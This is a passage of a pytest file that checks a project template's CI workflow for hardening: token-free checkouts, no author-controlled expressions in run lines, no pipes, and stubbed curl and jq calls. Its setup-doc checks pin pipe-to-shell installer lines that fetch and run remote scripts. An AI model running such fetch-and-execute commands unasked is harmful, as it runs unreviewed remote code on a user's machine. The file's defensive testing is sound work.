        ("tools/records_only.py", 'tools/records_only.py --base "$BASE"', "its run line is not"),
        ("tools/records_only.py", "tools/records_only.py ${{ github.head_ref }}", "holds a `$`"),
        ("uv run --no-sync python", "uv run python", "its run line is not"),
    ],
)
def test_a_records_only_step_that_is_not_whole_is_a_problem(old: str, new: str, problem: str) -> None:
    _needs_a_tests_stage()
    assert old in _RECORDS_STEP
    problems = records_step_problems(_a_workflow(_RECORDS_STEP.replace(old, new), RECORDS_ONLY_IF))
    assert any(problem in found for found in problems), problems


def test_a_second_changes_step_and_one_after_the_tests_are_problems() -> None:
    _needs_a_tests_stage()
    assert "2 steps have" in records_step_problems(_a_workflow(_RECORDS_STEP * 2, RECORDS_ONLY_IF))[0]
    late = _a_workflow("", RECORDS_ONLY_IF).replace("  commits:", _RECORDS_STEP + "  commits:")
    assert "comes after the step that waits on it" in records_step_problems(late)[0]


def test_the_matrix_lists_both_systems_and_the_job_reads_the_repository_only() -> None:
    text = "\n".join(ln for ln in WORKFLOW.read_text(encoding="utf-8").splitlines() if not ln.lstrip().startswith("#"))
    legs = re.findall(r"^\s*- ((?:windows|ubuntu)-latest)\s*$", text, flags=re.MULTILINE)
    assert sorted(legs) == ["ubuntu-latest", "windows-latest"]
    assert re.search(r"^permissions:\s*\n\s+contents: read\s*$", text, flags=re.MULTILINE)


def test_dependabot_follows_the_package_manager_the_project_uses() -> None:
    if (ROOT / "uv.lock").exists():
        text = (ROOT / ".github" / "dependabot.yml").read_text(encoding="utf-8")
        assert 'package-ecosystem: "uv"' in text and 'package-ecosystem: "pip"' not in text


def test_the_workflow_syncs_before_any_stage_and_never_pipes_a_stage() -> None:
    commands = workflow_commands(WORKFLOW.read_text(encoding="utf-8"))
    stages = _stage_commands()
    assert "uv sync --group dev" in commands
    assert commands.index("uv sync --group dev") < commands.index(stages[0])
    for command in commands:
        assert "|" not in command and "||" not in command, f"a pipe can swallow a failure: {command!r}"


def test_the_workflow_does_not_cancel_the_other_system_when_one_fails() -> None:
    uncommented = "\n".join(
        ln for ln in WORKFLOW.read_text(encoding="utf-8").splitlines() if not ln.lstrip().startswith("#")
    )
    assert re.search(r"^\s+fail-fast: false\s*$", uncommented, flags=re.MULTILINE)


def test_the_check_runner_lists_what_the_workflow_parity_test_compares(tmp_path: Path) -> None:
    ran = subprocess.run(
        [sys.executable, str(ROOT / "tools" / "check.py"), "--list", "--root", str(ROOT)],
        capture_output=True,
        text=True,
        check=False,
    )
    assert ran.returncode == 0, ran.stderr
    listed = [line.split("\t", 1)[1] for line in ran.stdout.splitlines()]
    assert listed == _stage_commands()


@pytest.mark.parametrize(
    "path", ["Makefile", ".githooks/pre-commit", ".githooks/commit-msg", ".github/workflows/ci.yml"]
)
def test_every_file_the_gate_rests_on_exists(path: str) -> None:
    assert (ROOT / path).is_file()


# ---- the standard describes the runner
def test_the_stage_table_in_the_tooling_standard_is_the_check_runners_stage_list() -> None:
    """The table is compared with ``ALL_STAGES`` in both directions, in order, and on every column."""
    rows = []
    for line in (ROOT / "Docs/standards/tooling.md").read_text(encoding="utf-8").splitlines():
        cells = [c.strip() for c in line.strip().strip("|").split("|")]
        if len(cells) == 5 and cells[0].startswith("`") and cells[1].startswith("`uv "):
            rows.append((cells[0].strip("`"), cells[1].strip("`"), cells[2], cells[3]))
    runner = [(s.name, check.shell_form(s.argv), s.module, "yes" if s.fast else "no") for s in check.ALL_STAGES]
    assert rows == runner


# ---- the page a fresh machine is set up from (the machine-setup spec, *The page*)
TOOLING = ROOT / "Docs" / "standards" / "tooling.md"
SETUP_HEADING = "## Set up this machine"
#: What the section holds word for word: the install lines, the venv's proof, the activation scripts, the execution
#: policy's line and the doctor's command.
SETUP_FIXED_PARTS = (
    'powershell -ExecutionPolicy ByPass -c "irm https://astral.sh/uv/install.ps1 | iex"',
    "curl -LsSf https://astral.sh/uv/install.sh | sh",
    "uv run python -m site",
    r".venv\Scripts\activate.ps1",
    r".venv\Scripts\activate.bat",
    "Set-ExecutionPolicy -Scope Process Bypass",
    "uv run python tools/doctor.py",
)


def _section(lines: list[str], heading: str) -> list[str]:
    """The lines after the line ``heading``, up to the next ``## `` heading."""
    start = lines.index(heading) + 1
    end = next((i for i in range(start, len(lines)) if lines[i].startswith("## ")), len(lines))
    return lines[start:end]


def _flat(lines: list[str]) -> str:
    """The lines as one text, each run of white space one space: a wrapped line reads as the sentence it is."""
    return re.sub(r"\s+", " ", " ".join(lines))


@pins("Docs/standards/tooling.md")
def test_set_up_this_machine_has_six_steps_and_its_fixed_parts() -> None:
    lines = TOOLING.read_text(encoding="utf-8").splitlines()
    headings = [line for line in lines if line.startswith("## ")]
    assert SETUP_HEADING in headings, "tooling.md has no section to set up a machine from"
    at = headings.index(SETUP_HEADING)
    assert headings.index("## What a machine needs") < at < headings.index("## The check runner and its stages")
    section = _section(lines, SETUP_HEADING)
    steps = [found[1] for line in section if (found := re.match(r"(\d+)\. ", line))]
    assert steps == ["1", "2", "3", "4", "5", "6"]
    body = _flat(section).replace("\\|", "|")  # a table cell writes the pipe escaped
    for part in SETUP_FIXED_PARTS:
        assert part in body, part


@pins("Docs/standards/tooling.md")
def test_what_a_machine_needs_points_to_set_up_this_machine() -> None:
    needs = _flat(_section(TOOLING.read_text(encoding="utf-8").splitlines(), "## What a machine needs"))
    assert "[Set up this machine](#set-up-this-machine)" in needs
    assert "Then, once per clone: `uv sync`" not in needs


@pins("Docs/standards/tooling.md")
def test_step_4_says_what_site_prints() -> None:
    """``-m site`` prints reprs, so a Windows path shows its backslashes doubled (the deliberate review's probe)."""
    setup = _flat(_section(TOOLING.read_text(encoding="utf-8").splitlines(), SETUP_HEADING))
    assert "backslashes doubled" in setup, "step 4 shows a path -m site does not print"
    assert "python3.13" not in setup, "step 4 names a Python version that moves with .python-version"


@pins("Docs/standards/tooling.md")
def test_the_venvs_prompt_is_named_for_the_folder_not_the_project() -> None:
    """``uv`` names the venv after its folder: the trial's clone showed ``(clone-ps)`` (the machine-setup build)."""
    setup = _flat(_section(TOOLING.read_text(encoding="utf-8").splitlines(), SETUP_HEADING))
    assert "the name of the repository's folder" in setup, "step 6 does not say what the prompt is named for"
    assert "the project's name in brackets" not in setup


@pins("Docs/standards/tooling.md")
def test_the_editor_section_gives_the_setting_that_holds_before_the_stop() -> None:
    """Stopping the editor's Ruff server does not hold: the extension starts another (the machine-setup build)."""
    editor = _flat(
        _section(TOOLING.read_text(encoding="utf-8").splitlines(), "## An editor holding a tool open (Windows)")
    )
    setting_line = '`"ruff.importStrategy": "useBundled"`'
    assert setting_line in editor, "the editor section does not give the setting that keeps the lock off"
    setting = editor.index(setting_line)
    assert "user settings" in editor
    assert "*Ruff: Restart Server*" in editor
    assert setting < editor.index("*Ruff: Stop Server*")
    assert "Either stop the server" not in editor


# ---- the workflow follows the project's own default branch
@pytest.mark.skipif(
    (ROOT / "project.json").exists(),
    reason="runs only against the template's payload, not in a repository made from it",
)
@pytest.mark.parametrize("branch", ["main", "trunk", "release/1.x"])
def test_the_workflow_runs_on_pushes_to_the_projects_own_default_branch(tmp_path: Path, capsys, branch: str) -> None:
    import json

    import init

    answers = tmp_path / "answers.json"
    answers.write_text(
        json.dumps(
            {
                "name": "Example",
                "slug": "example",
                "owner": {"name": "Ada Example", "email": "ada@example.org"},
                "default_branch": branch,
                "signoff": True,
                "hygiene": [],
            }
        ),
        encoding="utf-8",
    )
    target = tmp_path / "made"
    argv = ["new", "--answers", str(answers), "--target", str(target), "--no-sync", "--no-checks"]
    assert init.main(argv, source=ROOT, today="2026-10-13", probe=_no_harness) == 0
    capsys.readouterr()
    text = (target / ".github/workflows/ci.yml").read_text(encoding="utf-8")
    assert f"branches: [{branch}]" in text and "{{" not in text.replace("${{", "")


# ---- the commits job: a CI check that is not a stage; the other step that is none, Records only, decides and
# judges nothing (Docs/standards/ci.md)
def test_the_workflow_checks_every_commit_of_a_pull_request() -> None:
    _holds_the_commits_job(WORKFLOW.read_text(encoding="utf-8"))


def _holds_the_commits_job(workflow: str) -> None:
    """The commits job of ``workflow``'s text, held to what the test above asserts of it."""
    job = _job(workflow, "commits")
    assert "if: github.event_name == 'pull_request'" in job
    assert "fetch-depth: 0" in job  # both ends of the range
    assert "BASE: ${{ github.event.pull_request.base.sha }}" in job
    assert "HEAD: ${{ github.event.pull_request.head.sha }}" in job
    assert "OPENED_BY: ${{ github.event.pull_request.user.login }}" in job  # GitHub's record, not the commit's text
    commands = workflow_commands(job)
    assert "PR_BODY: ${{ github.event.pull_request.body }}" in job  # through the environment, never the script (#302)
    assert 'printf \'%s\' "$PR_BODY" > "$RUNNER_TEMP/pr-body.md"' in commands  # where the forge cannot be read
    # The description as the forge holds it when the job runs, so a re-run after correcting it sees the correction
    # (#489): the event's copy is the description as it was when the event fired, and a re-run replays the event.
    assert "pull-requests: read" in job and "contents: read" in job  # the job's own token, and no more
    read = _step(job, "Read the description")
    assert "PR_NUMBER: ${{ github.event.pull_request.number }}" in read
    assert "GH_TOKEN: ${{ github.token }}" in read
    assert "GH_TOKEN" not in _step(job, "Commit messages")  # the step that runs the pull request's code has no token
    url = '"$GITHUB_API_URL/repos/$GITHUB_REPOSITORY/pulls/$PR_NUMBER"'  # the forge's own API, an enterprise one too
    assert f"url={url}" in workflow_commands(read)
    # An empty description is null on the forge, and an answer with no body field, or one that is not an object, is
    # no answer (#523). The text is pinned here and its meaning is jq's: the run below uses the real jq where there
    # is one (the CI legs), and a stand-in that reads only the -e flag and the filter's guards where there is none.
    assert """jq -er 'if type == "object" and has("body") then (.body // "") else error("no body field") end'""" in read
    # The step that runs the pull request's code finds no token in the checkout's git config either (#523).
    checkout = job.split("- name:")[0]  # the checkout, the job's first step, has no name
    assert CHECKOUT_USES.search(checkout) and "persist-credentials: false" in checkout
    want = (
        'uv run --no-sync python tools/check_commit_msg.py --range "$BASE..$HEAD" --opened-by "$OPENED_BY" '
        '--pr-body "$RUNNER_TEMP/pr-body.md"'
    )
    assert want in commands
    assert not [c for c in commands if "${{" in c], "an expression in a run line runs text an author controls"


#: A checkout step's ``uses``: the action ``checkout`` under any owner, ``actions/checkout`` on github.com or
#: a forge's mirror of it under its own owner (#566).
CHECKOUT_USES = re.compile(r"uses: [\w.-]+/checkout@")


def _checkouts(text: str) -> list[str]:
    """Each checkout step (``CHECKOUT_USES``) of a workflow, from its ``- `` line to the next step or the end of the
    job, whichever key the step is written with first (``- uses:`` or ``- name:``); a commented-out line is not a
    step."""
    lines = text.splitlines()
    found: list[str] = []
    for i, line in enumerate(lines):
        if not re.match(r"^\s*- ", line):
            continue
        indent = len(line) - len(line.lstrip())
        body = [line]
        for after in lines[i + 1 :]:
            if after.strip() and len(after) - len(after.lstrip()) <= indent:
                break  # the next step, or the next job
            body.append(after)
        # the step's own uses key: on its dash line, or on a line at its keys' indent (indent + 2), never deeper
        keys = [line[indent + 2 :]] + [b[indent + 2 :] for b in body[1:] if len(b) - len(b.lstrip()) == indent + 2]
        if any(CHECKOUT_USES.match(key) for key in keys):
            found.append("\n".join(body))
    return found


#: The workflows whose jobs run code a pull request can change; the template's own two are not in a made repository.
CHECKOUT_WORKFLOWS = (WORKFLOW, ROOT / ".github/workflows/payload.yml", ROOT / "payload/.github/workflows/ci.yml")
#: The jobs the seed workflow gives a made repository. Its workflow is project-owned, so a job the project adds is its
#: own to decide: one that needs git to authenticate keeps its token (#542's review).
SEEDED_JOBS = ("changed", "check", "commits")
#: A repository made from the template: it has its records, and is not the template, which holds the payload.
MADE_REPOSITORY = (ROOT / "project.json").is_file() and not (ROOT / "payload").is_dir()


def checkouts_keeping_the_token(text: str, made: bool) -> list[str]:
    """The checkout steps of a workflow that leave the job's token in git config: every one in the template, and in
    a made repository only those of the jobs the template seeds."""
    if made:
        named = [name for name in SEEDED_JOBS if f"  {name}:" in text.splitlines()]
        steps = [step for name in named for step in _checkouts(_job(text, name))]
    else:
        steps = _checkouts(text)
    return [s for s in steps if not re.search(r"^\s*persist-credentials: false\b", s, re.M)]


@pytest.mark.parametrize("workflow", CHECKOUT_WORKFLOWS, ids=lambda p: p.relative_to(ROOT).as_posix())
def test_every_checkout_leaves_no_token_in_git_config(workflow: Path) -> None:
    # #542: actions/checkout writes the job's token into .git/config unless told not to, and every job here runs code
    # a pull request can change (the scheduled changed job reads only git log, which needs none either)
    if not workflow.is_file():
        pytest.skip(f"{workflow.relative_to(ROOT).as_posix()} is the template's own, not in a made repository")
    text = workflow.read_text(encoding="utf-8")
    assert _checkouts(text), "no checkout found: the reader no longer matches the workflow"
    keeping = [s.splitlines()[0].strip() for s in checkouts_keeping_the_token(text, MADE_REPOSITORY)]
    assert keeping == [], f"{len(keeping)} checkouts keep the token"


_TWO_JOBS = (
    "jobs:\n"
    "  check:\n    steps:\n      - uses: actions/checkout@v7\n        with:\n          persist-credentials: false\n"
    "  deploy:\n    steps:\n      - uses: actions/checkout@v7\n        with:\n          fetch-depth: 0\n"
)


def test_in_the_template_every_checkout_is_held_and_a_project_s_own_job_is_named() -> None:
    # #542's review: the template holds every checkout of its own workflows and of the seed
    assert [s.splitlines()[0].strip() for s in checkouts_keeping_the_token(_TWO_JOBS, made=False)] == [
        "- uses: actions/checkout@v7"
    ]


def test_in_a_made_repository_only_the_seeded_jobs_checkouts_are_held() -> None:
    # A job the project added is the project's: one that needs git to authenticate keeps its token
    assert checkouts_keeping_the_token(_TWO_JOBS, made=True) == []
    unported = _TWO_JOBS.replace("persist-credentials: false", "fetch-depth: 0")
    assert len(checkouts_keeping_the_token(unported, made=True)) == 1  # a seeded job is still held


def test_the_checkout_reader_sees_each_step_and_a_missing_setting() -> None:
    text = (
        "jobs:\n  a:\n    steps:\n      - uses: actions/checkout@v7\n        with:\n          fetch-depth: 0\n"
        "      - name: x\n        run: echo persist-credentials: false\n"
        "  b:\n    steps:\n      - uses: actions/checkout@v7\n        with:\n          persist-credentials: false\n"
        "      # - uses: actions/checkout@v7\n"
        "  c:\n    steps:\n      - name: Check out\n        uses: actions/checkout@v7\n        with:\n"
        "          fetch-depth: 0\n      - run: echo persist-credentials: false\n"
        "      - name: not a checkout\n        run: echo actions/checkout@v7\n"
    )
    steps = _checkouts(text)
    assert len(steps) == 3  # a step written name-first is a step too (#542's second review)
    assert "persist-credentials" not in steps[0]  # the next step's text is not the checkout's
    assert "persist-credentials: false" in steps[1]
    assert steps[2].startswith("      - name: Check out") and "persist-credentials" not in steps[2]


def test_the_checkout_reader_sees_a_forge_s_mirror_of_the_checkout_action() -> None:
    """A forge that mirrors github.com's actions under its own owner names the checkout ``<owner>/checkout``: it is
    the same action, writes the same token, and is held the same way. A step of another name is not a checkout."""
    text = (
        "jobs:\n  a:\n    steps:\n      - uses: mirror/checkout@v7\n        with:\n          fetch-depth: 0\n"
        "  b:\n    steps:\n      - uses: mirror/checkout@v7\n        with:\n          persist-credentials: false\n"
        "      - uses: mirror/checkout-cache@v1\n"
    )
    assert len(_checkouts(text)) == 2
    assert [s.splitlines()[0].strip() for s in checkouts_keeping_the_token(text, made=False)] == [
        "- uses: mirror/checkout@v7"
    ]
    assert CHECKOUT_USES.search("      - uses: mirror/checkout@v7\n")
    assert not CHECKOUT_USES.search("      - uses: mirror/checkout-cache@v1\n")


def test_the_commits_job_s_checkout_is_found_under_a_forge_s_mirror() -> None:
    """#566: the commits job's checkout, written as a forge's mirror of the action, is still the checkout."""
    mirrored, count = CHECKOUT_USES.subn("uses: mirror/checkout@", WORKFLOW.read_text(encoding="utf-8"))
    assert count, "no checkout found: the reader no longer matches the workflow"
    _holds_the_commits_job(mirrored)


def _posix_bash() -> str | None:
    """A bash that runs a POSIX script with POSIX paths: Git's own on Windows (never WSL's, which runs in another
    system), else the system's. ``None`` when there is none."""
    if sys.platform != "win32":
        return shutil.which("bash")
    git = shutil.which("git")
    if git is None:
        return None
    for top in Path(git).resolve().parents[:3]:
        for candidate in (top / "bin" / "bash.exe", top / "usr" / "bin" / "bash.exe"):
            if candidate.is_file():
                return str(candidate)
    return None


#: Stand-ins for the runner's curl and jq. curl records its arguments and answers as the case says: a description, a
#: null one, a page that is not JSON (a proxy's), no answer, an answer with no body field, or a refusal (-f turns an
#: HTTP error into exit 22).
_CURL_STUB = """#!/bin/bash
printf '%s\\n' "$@" > "$CALLS"
out=""
while [ $# -gt 0 ]; do
  if [ "$1" = "-o" ]; then out="$2"; shift; fi
  shift
done
case "$CASE" in
  body) printf '{"body":"the corrected description"}' > "$out" ;;
  null) printf '{"body":null}' > "$out" ;;
  garbage) printf '<html>a proxy page</html>' > "$out" ;;
  empty) : > "$out" ;;
  nobody) printf '{}' > "$out" ;;
  notobject) printf 'null' > "$out" ;;
  refused) echo "curl: (22) The requested URL returned error: 404" >&2; exit 22 ;;
esac
"""
_JQ_STUB = '#!/bin/bash\nexec "$PY" "$JQ_PY" "$@"\n'
#: As the runner's jq answers the step's filter (#523): empty input is no value, so exit 0 and nothing printed, or 4
#: under -e; a filter that asks for a body field fails (5) on an answer that has none; a page that is not JSON fails.
#: A filter with no guard reads a JSON null as an empty description, as jq's ``.body // ""`` does on null; with one,
#: any answer that is not an object fails (5). Used only where there is no real jq.
_JQ_PY = """import json
import sys

*args, path = sys.argv[1:]
flags = "".join(a[1:] for a in args if a.startswith("-") and not a.startswith("--"))
program = next(a for a in args if not a.startswith("-"))
with open(path, encoding="utf-8") as f:
    text = f.read()
if not text.strip():
    sys.exit(4 if "e" in flags else 0)
try:
    data = json.loads(text)
except ValueError as e:
    sys.exit(f"jq: error: {e}")
if data is None and "has(" not in program:  # .body of null is null; has() on null is an error
    print("")
    sys.exit(0)
if not isinstance(data, dict) or ("body" not in data and 'has("body")' in program):
    print("jq: error: no body field", file=sys.stderr)
    sys.exit(5)
body = data.get("body")
print("" if body is None else body)
"""


@pytest.mark.parametrize(
    ("case", "body", "warned"),
    [
        ("body", "the corrected description\n", False),
        ("null", "\n", False),
        ("garbage", "the event's copy", True),
        ("empty", "the event's copy", True),  # a 200 with no answer is not an empty description (#523)
        ("nobody", "the event's copy", True),  # nor is an answer with no body field
        ("notobject", "the event's copy", True),  # nor one that is not an object
        ("refused", "the event's copy", True),
    ],
)
def test_the_description_is_the_forges_and_the_events_copy_only_where_the_forge_cannot_be_read(
    tmp_path: Path, case: str, body: str, warned: bool
) -> None:
    bash = _posix_bash()
    if bash is None:
        pytest.skip("needs a POSIX bash: Git's own on Windows, the system's elsewhere")
    read = _step(_job(WORKFLOW.read_text(encoding="utf-8"), "commits"), "Read the description")
    bin_dir = tmp_path / "bin"
    bin_dir.mkdir()
    stubs = [("curl", _CURL_STUB)]
    if shutil.which("jq") is None:  # the real jq where there is one, so its meaning of the filter is what is tested
        stubs.append(("jq", _JQ_STUB))
    for name, text in stubs:
        (bin_dir / name).write_text(text, encoding="utf-8", newline="\n")
        (bin_dir / name).chmod(0o755)
    (tmp_path / "jq.py").write_text(_JQ_PY, encoding="utf-8")
    (tmp_path / "step.sh").write_text("\n".join(workflow_commands(read)) + "\n", encoding="utf-8", newline="\n")
    runner = 'PATH="$(cd "$(dirname "$0")" && pwd)/bin:$PATH"\n. "$(dirname "$0")/step.sh"\n'
    (tmp_path / "run.sh").write_text(runner, encoding="utf-8", newline="\n")
    env = {
        **os.environ,
        "CASE": case,
        "CALLS": (tmp_path / "calls.txt").as_posix(),
        "PY": Path(sys.executable).as_posix(),
        "JQ_PY": (tmp_path / "jq.py").as_posix(),
        "RUNNER_TEMP": tmp_path.as_posix(),
        "GITHUB_API_URL": "https://forge.example/api/v3",
        "GITHUB_REPOSITORY": "owner/name",
        "PR_NUMBER": "7",
        "GH_TOKEN": "the-token",
        "PR_BODY": "the event's copy",
    }
    result = subprocess.run(
        [bash, "-e", (tmp_path / "run.sh").as_posix()], env=env, capture_output=True, text=True, check=False
    )
    assert result.returncode == 0, result.stdout + result.stderr
    assert (tmp_path / "pr-body.md").read_text(encoding="utf-8") == body
    assert ("::warning::" in result.stdout) is warned
    calls = (tmp_path / "calls.txt").read_text(encoding="utf-8").splitlines()
    assert calls[-1] == "https://forge.example/api/v3/repos/owner/name/pulls/7"
    assert "Authorization: Bearer the-token" in calls and "-fsS" in calls  # a refusal is a failure, not a page
    assert calls[calls.index("--max-time") + 1] == "20"  # a forge that hangs is a failure, not the job's 5 minutes
    assert calls[calls.index("--retry") + 1] == "3" and "--retry-all-errors" in calls  # one blip is not the stale copy
